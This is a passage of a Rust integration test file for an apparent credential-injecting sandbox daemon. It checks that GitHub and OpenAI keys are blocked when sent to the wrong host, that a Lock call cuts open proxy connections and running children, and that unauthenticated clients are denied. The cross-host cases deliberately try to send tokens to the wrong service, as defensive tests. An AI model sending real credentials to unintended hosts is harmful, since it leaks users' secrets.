    assert!(!oai_ok.stdout.contains(REAL_OAI));

    let gh_on_oai = run_via_daemon(
        &fx.client,
        "github,llm",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https_env(
                "api.openai.com",
                "GET",
                "/v1/models",
                "GH_TOKEN",
                "token %s",
            ),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("github key on openai");
    assert!(
        gh_on_oai.stdout.contains("403"),
        "cross-host github key must be 403: {}",
        gh_on_oai.stdout
    );
    assert!(!gh_on_oai.stdout.contains(REAL));
    assert!(!gh_on_oai.tripwire);

    let oai_on_gh = run_via_daemon(
        &fx.client,
        "github,llm",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https_env(
                "api.github.com",
                "GET",
                "/repos/o/r",
                "OPENAI_API_KEY",
                "Bearer %s",
            ),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("openai key on github");
    assert!(
        oai_on_gh.stdout.contains("403"),
        "cross-host openai key must be 403: {}",
        oai_on_gh.stdout
    );
    assert!(!oai_on_gh.stdout.contains(REAL_OAI));
    assert!(!oai_on_gh.tripwire);

    let gh_hits = gh_origin.log.hits.lock().await;
    let oai_hits = oai_origin.log.hits.lock().await;
    assert!(gh_hits.iter().any(|hit| hit.contains(REAL)));
    assert!(oai_hits.iter().any(|hit| hit.contains(REAL_OAI)));
    assert!(!gh_hits.iter().any(|hit| hit.contains(REAL_OAI)));
    assert!(!oai_hits.iter().any(|hit| hit.contains(REAL)));
    fx.guard.kill();
}

#[tokio::test]
async fn lock_closes_open_proxy_and_ends_running_child() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    let start = fx
        .client
        .call(
            "RunStart",
            json!({
                "profile": "github",
                "allow": [],
                "cwd": fx.cwd,
                "argv0": "python3",
                "timeout_s": 30
            }),
        )
        .await
        .expect("start");
    let proxy_sock = start["proxy_sock"].as_str().expect("sock").to_string();
    let mut proxy = tokio::net::UnixStream::connect(&proxy_sock)
        .await
        .expect("proxy connect");
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    proxy
        .write_all(b"CONNECT api.github.com:443 HTTP/1.1\r\nHost: api.github.com:443\r\n\r\n")
        .await
        .expect("connect write");
    let mut buf = vec![0u8; 1024];
    let n = proxy.read(&mut buf).await.expect("connect read");
    let head = String::from_utf8_lossy(&buf[..n]);
    assert!(head.contains("200"), "CONNECT failed: {head}");

    let ready = fx.cwd.join("lock_child.flag");
    let cmd = format!("echo running > {}; sleep 60", ready.display());
    let run_client = fx.client.clone();
    let run_cwd = fx.cwd.clone();
    let mut run_task = tokio::spawn(async move {
        run_via_daemon(
            &run_client,
            "github",
            &[],
            &["sh".into(), "-c".into(), cmd],
            &run_cwd,
            60,
        )
        .await
    });
    let wait_ready = Instant::now();
    while !ready.exists() {
        assert!(
            wait_ready.elapsed() < Duration::from_secs(10),
            "sandboxed child never became ready"
        );
        tokio::time::sleep(Duration::from_millis(50)).await;
    }

    let locked_at = Instant::now();
    fx.client.call("Lock", json!({})).await.expect("lock");

    let mut eof = [0u8; 16];
    let proxy_closed = tokio::time::timeout(Duration::from_secs(5), proxy.read(&mut eof))
        .await
        .expect("proxy connection stayed open after Lock");
    assert!(
        matches!(proxy_closed, Ok(0) | Err(_)),
        "Lock must close the already-open proxy connection, got {proxy_closed:?}"
    );

    let outcome = tokio::time::timeout(Duration::from_secs(10), &mut run_task)
        .await
        .expect("run_via_daemon child survived Lock")
        .expect("join run")
        .expect("run_via_daemon");
    assert_ne!(outcome.code, 0, "locked run must fail closed");
    assert!(
        locked_at.elapsed() < Duration::from_secs(5),
        "run_via_daemon did not end promptly after Lock"
    );
    fx.guard.kill();
}

#[tokio::test]
async fn second_client_without_session_token_cannot_kill_or_subscribe() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    let start = fx
        .client
        .call(
            "RunStart",
            json!({
                "profile": "github",
                "allow": [],
                "cwd": fx.cwd,
                "argv0": "true",
                "timeout_s": 20
            }),
        )
        .await
        .expect("start");
    let session_id = start["session_id"].as_str().expect("sid").to_string();
    let stranger = Client::new(fx.client.sock().to_path_buf());
    let kill = stranger
        .call("RunKill", json!({ "session_id": session_id }))
        .await
        .expect_err("RunKill without session token");
    assert!(
        kill.to_string().contains("DENIED_PEER"),
        "RunKill without token: {kill}"
    );
    let subscribe = stranger
        .subscribe(&session_id)
        .await
        .expect_err("subscribe without session token");
    assert!(
        subscribe.to_string().contains("DENIED_PEER"),
        "subscribe without token: {subscribe}"
    );
    fx.client
        .call(
            "RunEnd",
            json!({ "session_id": session_id, "exit_code": 0 }),
        )
        .await
        .expect("owner can still end the session");
    fx.guard.kill();
}
